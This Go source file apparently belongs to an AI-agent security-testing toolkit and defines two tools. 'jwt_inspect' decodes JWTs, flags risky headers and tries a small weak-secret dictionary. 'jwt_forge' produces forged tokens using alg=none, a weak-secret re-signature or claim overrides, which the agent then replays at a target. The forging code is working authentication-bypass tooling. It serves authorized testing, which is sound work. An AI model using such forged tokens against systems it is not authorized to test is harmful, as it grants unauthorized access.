package agent

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/subtle"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strconv"
	"strings"
	"time"

	actool "github.com/Autumn-27/norma/tool"
)

// jwt_inspect decodes a JWT and reports structural and configuration risks. It
// never sends the token anywhere. The weak-secret check only tries a small
// built-in dictionary plus caller-supplied candidates against HS* signatures;
// it is a configuration check, not a cracking service.
type jwtRisk struct {
	Code     string `json:"code"`
	Severity string `json:"severity"`
	Detail   string `json:"detail"`
}

type jwtInspection struct {
	Header                map[string]any `json:"header"`
	Payload               map[string]any `json:"payload"`
	Algorithm             string         `json:"algorithm"`
	SignatureBytes        int            `json:"signature_bytes"`
	TokenSHA256           string         `json:"token_sha256"`
	HMACCandidatesChecked int            `json:"hmac_candidates_checked"`
	WeakSecret            string         `json:"weak_secret,omitempty"`
	Risks                 []jwtRisk      `json:"risks"`
	Note                  string         `json:"note"`
}

var jwtDefaultSecrets = []string{
	"secret", "password", "123456", "12345678", "changeme", "jwt", "jwtsecret",
	"your-256-bit-secret", "secretkey", "admin", "test", "dev", "development",
	"supersecret", "mysecret", "s3cr3t", "qwerty", "letmein", "welcome", "default", "key",
}

func inspectJWT(token string, extraSecrets []string) (*jwtInspection, error) {
	token = strings.TrimSpace(token)
	token = strings.TrimPrefix(token, "Bearer ")
	token = strings.TrimPrefix(token, "bearer ")
	token = strings.Trim(token, "\"'")
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("not a JWT: expected 3 dot-separated parts, got %d", len(parts))
	}
	headerRaw, err := jwtDecodePart(parts[0])
	if err != nil {
		return nil, fmt.Errorf("header is not base64url: %w", err)
	}
	payloadRaw, err := jwtDecodePart(parts[1])
	if err != nil {
		return nil, fmt.Errorf("payload is not base64url: %w", err)
	}
	var header, payload map[string]any
	if err := json.Unmarshal(headerRaw, &header); err != nil {
		return nil, fmt.Errorf("header is not JSON: %w", err)
	}
	if err := json.Unmarshal(payloadRaw, &payload); err != nil {
		return nil, fmt.Errorf("payload is not JSON: %w", err)
	}
	sig, err := jwtDecodePart(parts[2])
	if err != nil {
		return nil, fmt.Errorf("signature is not base64url: %w", err)
	}
	out := &jwtInspection{
		Header: header, Payload: payload, Algorithm: jwtString(header["alg"]),
		SignatureBytes: len(sig), TokenSHA256: jsSHA256([]byte(token)),
		Risks: []jwtRisk{},
	}
	addRisk := func(code, severity, detail string) {
		out.Risks = append(out.Risks, jwtRisk{Code: code, Severity: severity, Detail: detail})
	}
	alg := strings.ToUpper(out.Algorithm)
	if alg == "" || alg == "NONE" {
		addRisk("alg_none", "critical", "the token declares alg=none or no algorithm; any payload is accepted if the verifier honours it")
	} else if !strings.HasPrefix(alg, "HS") && !strings.HasPrefix(alg, "RS") && !strings.HasPrefix(alg, "ES") && !strings.HasPrefix(alg, "PS") && alg != "EDDSA" {
		addRisk("alg_unusual", "medium", "unrecognized algorithm "+out.Algorithm)
	}
	if kid := jwtString(header["kid"]); kid != "" {
		lower := strings.ToLower(kid)
		if strings.Contains(lower, "../") || strings.Contains(lower, "..\\") || strings.Contains(lower, "%2e%2e") || strings.HasPrefix(kid, "/") || strings.Contains(lower, "..%2f") {
			addRisk("kid_path_traversal", "high", "kid looks like a path or traversal sequence: "+kid)
		}
	}
	if jku := jwtString(header["jku"]); jku != "" {
		addRisk("jku_present", "high", "jku points to an attacker-influenceable key set URL: "+jku)
	}
	if x5u := jwtString(header["x5u"]); x5u != "" {
		addRisk("x5u_present", "high", "x5u points to an external certificate URL: "+x5u)
	}
	now := time.Now().Unix()
	if exp, ok := jwtNumber(payload["exp"]); ok {
		if exp <= now {
			addRisk("token_expired", "info", "exp is in the past; re-authenticate before replaying")
		}
	} else {
		addRisk("missing_exp", "medium", "payload has no numeric exp claim; the token may not expire")
	}
	if nbf, ok := jwtNumber(payload["nbf"]); ok && nbf > now {
		addRisk("nbf_in_future", "low", "nbf is in the future")
	}
	if iat, ok := jwtNumber(payload["iat"]); ok && iat > now+300 {
		addRisk("iat_in_future", "low", "iat is in the future")
	}

	if strings.HasPrefix(alg, "HS") {
		candidates := append([]string{}, jwtDefaultSecrets...)
		for _, s := range extraSecrets {
			if strings.TrimSpace(s) != "" {
				candidates = append(candidates, s)
			}
		}
		if len(candidates) > 200 {
			candidates = candidates[:200]
		}
		signingInput := parts[0] + "." + parts[1]
		for _, secret := range candidates {
			out.HMACCandidatesChecked++
			mac, ok := jwtHMAC(alg, []byte(secret), signingInput)
			if ok && len(mac) == len(sig) && subtle.ConstantTimeCompare(mac, sig) == 1 {
				out.WeakSecret = secret
				addRisk("weak_hmac_secret", "critical", "signature matches the dictionary secret; rotate the signing key")
				break
			}
		}
	}
	if len(sig) == 0 && alg != "NONE" {
		addRisk("missing_signature", "high", "the signature segment is empty")
	}
	out.Note = "Decoded locally; no network request. Risks are configuration observations, not proof of exploitability: confirm the verifier's behaviour and the token's scope before reporting."
	return out, nil
}

func jwtDecodePart(part string) ([]byte, error) {
	if part == "" {
		return []byte{}, nil
	}
	if b, err := base64.RawURLEncoding.DecodeString(part); err == nil {
		return b, nil
	}
	return base64.URLEncoding.DecodeString(part)
}

func jwtString(v any) string {
	s, _ := v.(string)
	return strings.TrimSpace(s)
}

func jwtNumber(v any) (int64, bool) {
	switch n := v.(type) {
	case float64:
		return int64(n), true
	case int64:
		return n, true
	case json.Number:
		i, err := n.Int64()
		return i, err == nil
	case string:
		i, err := strconv.ParseInt(strings.TrimSpace(n), 10, 64)
		return i, err == nil
	default:
		return 0, false
	}
}

func jwtHMAC(alg string, key []byte, signingInput string) ([]byte, bool) {
	switch alg {
	case "HS256":
		m := hmac.New(sha256.New, key)
		m.Write([]byte(signingInput))
		return m.Sum(nil), true
	case "HS384":
		m := hmac.New(sha512.New384, key)
		m.Write([]byte(signingInput))
		return m.Sum(nil), true
	case "HS512":
		m := hmac.New(sha512.New, key)
		m.Write([]byte(signingInput))
		return m.Sum(nil), true
	default:
		return nil, false
	}
}

func (t *ToolSet) jwtInspect() actool.CoreTool {
	return writeTool("jwt_inspect",
		"Decode a JWT locally and report header/payload, algorithm, expiry and configuration risks: alg=none, missing exp, nbf/iat in the future, kid path traversal, jku/x5u injection points, empty signature, and a small built-in HS256/384/512 weak-secret dictionary (plus optional caller-supplied candidates). It never sends the token anywhere and never modifies it. Use it when a captured token is the authorization material for an API test; a weak secret or alg=none is a lead that still needs a forged request showing impact.",
		obj(map[string]any{
			"token":   str("the JWT, with or without a leading Bearer "),
			"secrets": map[string]any{"type": "array", "description": "optional additional HMAC secret candidates (capped at 200 total with the built-in dictionary)", "items": str("candidate secret")},
		}, "token"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				Token   string   `json:"token"`
				Secrets []string `json:"secrets"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("invalid input: " + err.Error()), nil
			}
			out, err := inspectJWT(a.Token, a.Secrets)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return jsonResult(out)
		})
}

type jwtForgeInput struct {
	Token     string         `json:"token"`
	Attack    string         `json:"attack"`
	Secret    string         `json:"secret,omitempty"`
	Claims    map[string]any `json:"claims,omitempty"`
	Kid       string         `json:"kid,omitempty"`
	Algorithm string         `json:"algorithm,omitempty"`
}

type jwtForgeOutput struct {
	Token      string         `json:"token"`
	Header     map[string]any `json:"header"`
	Payload    map[string]any `json:"payload"`
	Attack     string         `json:"attack"`
	CurlHeader string         `json:"curl_header"`
	Note       string         `json:"note"`
}

// forgeJWT builds a test token from an existing one. It is deliberately a
// local transformation: no request is sent, and the caller must still replay
// the token against the target to prove the verifier accepts it.
func forgeJWT(token string, in jwtForgeInput) (*jwtForgeOutput, error) {
	token = strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(token, "Bearer "), "bearer "))
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("not a JWT: expected 3 dot-separated parts, got %d", len(parts))
	}
	headerRaw, err := jwtDecodePart(parts[0])
	if err != nil {
		return nil, fmt.Errorf("header is not base64url: %w", err)
	}
	payloadRaw, err := jwtDecodePart(parts[1])
	if err != nil {
		return nil, fmt.Errorf("payload is not base64url: %w", err)
	}
	var header, payload map[string]any
	if err := json.Unmarshal(headerRaw, &header); err != nil {
		return nil, fmt.Errorf("header is not JSON: %w", err)
	}
	if err := json.Unmarshal(payloadRaw, &payload); err != nil {
		return nil, fmt.Errorf("payload is not JSON: %w", err)
	}
	attack := strings.ToLower(strings.TrimSpace(in.Attack))
	if attack == "" {
		attack = "none"
	}
	if in.Algorithm != "" {
		header["alg"] = strings.TrimSpace(in.Algorithm)
	}
	if in.Kid != "" {
		header["kid"] = in.Kid
	}
	if len(in.Claims) > 0 {
		for k, v := range in.Claims {
			payload[k] = v
		}
	}
	alg := strings.ToUpper(jwtString(header["alg"]))
	switch attack {
	case "none":
		header["alg"] = "none"
		headerRaw, err = json.Marshal(header)
		if err != nil {
			return nil, err
		}
		payloadRaw, err = json.Marshal(payload)
		if err != nil {
			return nil, err
		}
		forged := base64.RawURLEncoding.EncodeToString(headerRaw) + "." + base64.RawURLEncoding.EncodeToString(payloadRaw) + "."
		return &jwtForgeOutput{
			Token: forged, Header: header, Payload: payload, Attack: attack,
			CurlHeader: "Authorization: Bearer " + forged,
			Note:       "alg=none token. Replay it against the target; a verifier that rejects none is not vulnerable.",
		}, nil
	case "weak_secret", "claims":
		secret := strings.TrimSpace(in.Secret)
		if secret == "" {
			inspection, ierr := inspectJWT(token, nil)
			if ierr != nil {
				return nil, ierr
			}
			secret = inspection.WeakSecret
		}
		if secret == "" {
			return nil, fmt.Errorf("attack %q needs a secret or a token whose weak HMAC secret is in the dictionary", attack)
		}
		if !strings.HasPrefix(alg, "HS") {
			return nil, fmt.Errorf("attack %q needs an HS* token, got %q", attack, alg)
		}
		headerRaw, err = json.Marshal(header)
		if err != nil {
			return nil, err
		}
		payloadRaw, err = json.Marshal(payload)
		if err != nil {
			return nil, err
		}
		signingInput := base64.RawURLEncoding.EncodeToString(headerRaw) + "." + base64.RawURLEncoding.EncodeToString(payloadRaw)
		sig, ok := jwtHMAC(alg, []byte(secret), signingInput)
		if !ok {
			return nil, fmt.Errorf("unsupported HMAC algorithm %q", alg)
		}
		forged := signingInput + "." + base64.RawURLEncoding.EncodeToString(sig)
		return &jwtForgeOutput{
			Token: forged, Header: header, Payload: payload, Attack: attack,
			CurlHeader: "Authorization: Bearer " + forged,
			Note:       "Signed with the supplied or dictionary secret. Replay it against the target; a valid signature alone is not proof of impact.",
		}, nil
	default:
		return nil, fmt.Errorf("attack must be none, weak_secret or claims")
	}
}

func (t *ToolSet) jwtForge() actool.CoreTool {
	return writeTool("jwt_forge",
		"Create a test JWT from a captured token: alg=none, re-sign with a weak/dictionary HMAC secret, or override claims and re-sign. It is a local transformation and sends nothing. Use it after jwt_inspect identifies a lead, then replay the forged token with http_request and show the protected action actually succeeds.",
		obj(map[string]any{
			"token":     str("the captured JWT, with or without Bearer "),
			"attack":    map[string]any{"type": "string", "enum": []any{"none", "weak_secret", "claims"}, "description": "none, weak_secret or claims; default none"},
			"secret":    str("HMAC secret for weak_secret/claims; omitted means use jwt_inspect's dictionary hit"),
			"claims":    map[string]any{"type": "object", "additionalProperties": map[string]any{}, "description": "payload claims to add or replace"},
			"kid":       str("optional kid header override"),
			"algorithm": str("optional alg override; weak_secret/claims require HS256/384/512"),
		}, "token"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				Token     string         `json:"token"`
				Attack    string         `json:"attack"`
				Secret    string         `json:"secret"`
				Claims    map[string]any `json:"claims"`
				Kid       string         `json:"kid"`
				Algorithm string         `json:"algorithm"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("invalid input: " + err.Error()), nil
			}
			out, err := forgeJWT(a.Token, jwtForgeInput{Token: a.Token, Attack: a.Attack, Secret: a.Secret, Claims: a.Claims, Kid: a.Kid, Algorithm: a.Algorithm})
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return toolResult(toolEnvelope{
				OK: true, Summary: "JWT test token generated",
				Vars: map[string]string{"FORGED_TOKEN": out.Token, "JWT_ATTACK": out.Attack},
				Data: map[string]any{"token": out.Token, "header": out.Header, "payload": out.Payload, "curl_header": out.CurlHeader},
				Raw:  out.Note,
			})
		})
}
